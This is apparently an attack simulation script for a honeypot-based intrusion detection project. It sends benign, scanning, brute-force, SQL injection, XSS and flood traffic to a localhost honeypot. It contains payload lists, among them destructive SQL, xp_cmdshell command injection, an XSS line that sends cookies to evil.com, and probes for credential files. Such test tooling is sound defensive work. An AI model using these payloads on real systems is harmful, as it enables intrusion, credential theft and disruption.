#!/usr/bin/env python3
"""
HoneyShield-IDS  —  Attack Simulation Script
=============================================
Sends realistic traffic to the ML-aware honeypot (port 8080)
which relays telemetry to the Flask hub (port 8000).

Profiles:
  benign       — Normal browsing: 3-5 GET / and /login
  scanner      — Path enumeration: 20+ rapid 404 requests
  brute_force  — Login spray: 10+ POST /login with cred combos
  exploit      — SQLi / XSS payloads via POST
  ddos         — High-volume rapid-fire GETs (flood)
  campaign     — Runs ALL profiles back-to-back

Usage:
  python simulate_attacks.py                     # default: campaign
  python simulate_attacks.py --profile scanner
  python simulate_attacks.py --profile campaign --rounds 3
"""

import requests
import time
import random
import argparse
import string
import json
import sys

HONEYPOT_URL = "http://localhost:8080"

# ── Colour helpers (works on most terminals) ─────────────────────────
GREEN  = "\033[92m"
YELLOW = "\033[93m"
RED    = "\033[91m"
CYAN   = "\033[96m"
RESET  = "\033[0m"
BOLD   = "\033[1m"

def ok(msg):   print(f"  {GREEN}✓{RESET} {msg}")
def warn(msg): print(f"  {YELLOW}⚠{RESET} {msg}")
def fail(msg): print(f"  {RED}✗{RESET} {msg}")
def hdr(msg):  print(f"\n{BOLD}{CYAN}{'━'*60}\n  {msg}\n{'━'*60}{RESET}")

# ── Payloads ──────────────────────────────────────────────────────────
SQLI_PAYLOADS = [
    "' OR '1'='1' --",
    "'; DROP TABLE users; --",
    "1' UNION SELECT username,password FROM users --",
    "admin'--",
    "' OR 1=1#",
    "1; EXEC xp_cmdshell('whoami')",
    "' UNION ALL SELECT NULL,NULL,CONCAT(username,0x3a,password) FROM users--",
]

XSS_PAYLOADS = [
    "<script>alert('XSS')</script>",
    "<img src=x onerror=alert(document.cookie)>",
    "<svg/onload=fetch('http://evil.com/steal?c='+document.cookie)>",
    "javascript:eval(atob('YWxlcnQoJ1hTUycp'))",
    "<iframe src='javascript:alert(1)'>",
]

SCAN_PATHS = [
    "/.env", "/wp-admin", "/phpmyadmin", "/admin/config.php",
    "/.git/HEAD", "/api/v1/debug", "/server-status", "/backup.sql",
    "/wp-login.php", "/.htaccess", "/robots.txt", "/sitemap.xml",
    "/cgi-bin/test", "/shell.php", "/cmd.asp", "/manager/html",
    "/console", "/debug/pprof", "/actuator/health", "/.aws/credentials",
    "/etc/passwd", "/proc/self/environ", "/admin/.htpasswd",
    "/config.yml", "/database.sqlite", "/dump.sql",
]

USERNAMES = ["admin", "root", "administrator", "user", "test", "guest",
             "support", "info", "webmaster", "postgres", "mysql", "oracle"]

PASSWORDS = ["admin", "password", "123456", "root", "toor", "admin123",
             "letmein", "welcome", "qwerty", "password1", "P@ssw0rd",
             "abc123", "monkey", "dragon", "master"]


def _rand_ip():
    """Generate a random spoofed source IP for variety in logs."""
    return f"{random.randint(10,223)}.{random.randint(0,255)}.{random.randint(0,255)}.{random.randint(1,254)}"


# ── 1. Benign ─────────────────────────────────────────────────────────
def simulate_benign():
    hdr("🟢  BENIGN USER  —  Normal browsing (expect LOW score)")
    paths = ['/', '/index.html', '/login', '/styles.css']
    n = random.randint(3, 5)
    for i in range(n):
        path = random.choice(paths)
        try:
            r = requests.get(f"{HONEYPOT_URL}{path}", timeout=3)
            ok(f"GET {path:30s}  →  {r.status_code}")
        except Exception:
            fail(f"GET {path} — connection failed")
        time.sleep(random.uniform(1.0, 3.0))   # human-like pacing


# ── 2. Scanner ────────────────────────────────────────────────────────
def simulate_scanner():
    hdr("🟡  PATH SCANNER  —  Rapid enumeration (expect MEDIUM-HIGH)")
    random.shuffle(SCAN_PATHS)
    for path in SCAN_PATHS[:20]:
        try:
            r = requests.get(f"{HONEYPOT_URL}{path}", timeout=1)
            status = r.status_code
            ok(f"GET {path:40s}  →  {status}")
        except requests.exceptions.ConnectionError:
            fail(f"GET {path} — BLOCKED!")
            break
        except Exception:
            warn(f"GET {path} — timeout")
        time.sleep(random.uniform(0.05, 0.2))   # fast scanning


# ── 3. Brute Force ───────────────────────────────────────────────────
def simulate_brute_force():
    hdr("🔴  BRUTE FORCE  —  Credential spray on /login (expect HIGH)")
    attempts = random.randint(10, 15)
    for i in range(attempts):
        user = random.choice(USERNAMES)
        pwd  = random.choice(PASSWORDS)
        payload = json.dumps({"username": user, "password": pwd})
        try:
            r = requests.post(
                f"{HONEYPOT_URL}/login",
                data=payload,
                headers={"Content-Type": "application/json"},
                timeout=2
            )
            ok(f"POST /login  {user:15s}:{pwd:15s}  →  {r.status_code}")
        except requests.exceptions.ConnectionError:
            fail(f"Attempt {i+1} — BLOCKED by auto-blocker!")
            break
        except Exception:
            warn(f"Attempt {i+1} — timeout")
        time.sleep(random.uniform(0.1, 0.5))


# ── 4. Exploit ────────────────────────────────────────────────────────
def simulate_exploit():
    hdr("🔴  WEB EXPLOIT  —  SQLi + XSS payloads (expect HIGH)")

    # SQLi via login form
    for payload in random.sample(SQLI_PAYLOADS, min(4, len(SQLI_PAYLOADS))):
        body = json.dumps({"username": payload, "password": "anything"})
        try:
            r = requests.post(
                f"{HONEYPOT_URL}/login",
                data=body,
                headers={"Content-Type": "application/json"},
                timeout=2
            )
            ok(f"SQLi  →  {r.status_code}  |  {payload[:50]}")
        except requests.exceptions.ConnectionError:
            fail("BLOCKED!"); break
        except Exception:
            warn("timeout")
        time.sleep(random.uniform(0.2, 0.5))

    # XSS via query parameters
    for payload in random.sample(XSS_PAYLOADS, min(3, len(XSS_PAYLOADS))):
        try:
            r = requests.get(
                f"{HONEYPOT_URL}/search?q={requests.utils.quote(payload)}",
                timeout=2
            )
            ok(f"XSS   →  {r.status_code}  |  {payload[:50]}")
        except requests.exceptions.ConnectionError:
            fail("BLOCKED!"); break
        except Exception:
            warn("timeout")
        time.sleep(random.uniform(0.2, 0.5))

    # Large JSON exploit payload
    mega_payload = json.dumps({
        f"field_{i}": "A" * 500 + "'; DROP TABLE users;--"
        for i in range(20)
    })
    try:
        r = requests.post(
            f"{HONEYPOT_URL}/api/v1/admin/exec",
            data=mega_payload,
            headers={"Content-Type": "application/json"},
            timeout=2
        )
        ok(f"MEGA PAYLOAD ({len(mega_payload)} bytes)  →  {r.status_code}")
    except Exception:
        warn("Mega payload — timeout or blocked")


# ── 5. DDoS ──────────────────────────────────────────────────────────
def simulate_ddos():
    hdr("🔴  DDoS FLOOD  —  Rapid-fire requests (expect HIGH)")
    count = 50
    start = time.time()
    success = 0
    for i in range(count):
        try:
            r = requests.get(f"{HONEYPOT_URL}/", timeout=0.5)
            success += 1
            if i % 10 == 0:
                ok(f"Flood packet {i+1}/{count}  →  {r.status_code}")
        except requests.exceptions.ConnectionError:
            fail(f"Packet {i+1} — BLOCKED!")
            break
        except Exception:
            pass
        # No sleep — as fast as possible
    elapsed = time.time() - start
    rate = success / max(elapsed, 0.001)
    warn(f"Sent {success}/{count} packets in {elapsed:.1f}s  ({rate:.0f} req/s)")


# ── Campaign (run all) ───────────────────────────────────────────────
def run_campaign(rounds=1):
    profiles = [
        ("benign",      simulate_benign),
        ("scanner",     simulate_scanner),
        ("brute_force", simulate_brute_force),
        ("exploit",     simulate_exploit),
        ("ddos",        simulate_ddos),
    ]
    for rnd in range(1, rounds + 1):
        if rounds > 1:
            print(f"\n{'='*60}")
            print(f"  CAMPAIGN ROUND {rnd}/{rounds}")
            print(f"{'='*60}")
        for name, fn in profiles:
            fn()
            # Pause between profiles so the dashboard shows distinct clusters
            time.sleep(2)


# ── CLI ───────────────────────────────────────────────────────────────
def main():
    parser = argparse.ArgumentParser(
        description="HoneyShield-IDS Attack Simulator",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="""
Examples:
  python simulate_attacks.py                        # full campaign
  python simulate_attacks.py --profile scanner      # single profile
  python simulate_attacks.py --profile campaign --rounds 3
        """
    )
    parser.add_argument(
        "--profile", type=str,
        choices=["benign", "scanner", "brute_force", "exploit", "ddos", "campaign"],
        default="campaign",
        help="Attack profile to simulate (default: campaign = all)"
    )
    parser.add_argument(
        "--rounds", type=int, default=1,
        help="Number of campaign rounds (only for 'campaign' profile)"
    )
    args = parser.parse_args()

    print(f"{BOLD}{CYAN}")
    print("  ╔══════════════════════════════════════════════════╗")
    print("  ║    HoneyShield-IDS  —  Attack Simulator         ║")
    print("  ║    Target: http://localhost:8080 (Honeypot)      ║")
    print("  ║    Hub:    http://localhost:8000 (Flask API)     ║")
    print("  ╚══════════════════════════════════════════════════╝")
    print(f"{RESET}")

    dispatch = {
        "benign":      simulate_benign,
        "scanner":     simulate_scanner,
        "brute_force": simulate_brute_force,
        "exploit":     simulate_exploit,
        "ddos":        simulate_ddos,
    }

    try:
        if args.profile == "campaign":
            run_campaign(args.rounds)
        else:
            dispatch[args.profile]()

        print(f"\n{BOLD}{GREEN}{'━'*60}")
        print(f"  ✅  Simulation complete!")
        print(f"  → Open the HoneyShield Dashboard to see results")
        print(f"  → http://localhost:5173")
        print(f"{'━'*60}{RESET}\n")

    except KeyboardInterrupt:
        print(f"\n{YELLOW}Simulation aborted by user.{RESET}")
    except requests.exceptions.ConnectionError:
        print(f"\n{RED}ERROR: Cannot connect to honeypot at {HONEYPOT_URL}")
        print(f"Make sure honeypot_http.py is running!{RESET}")
        sys.exit(1)


if __name__ == "__main__":
    main()
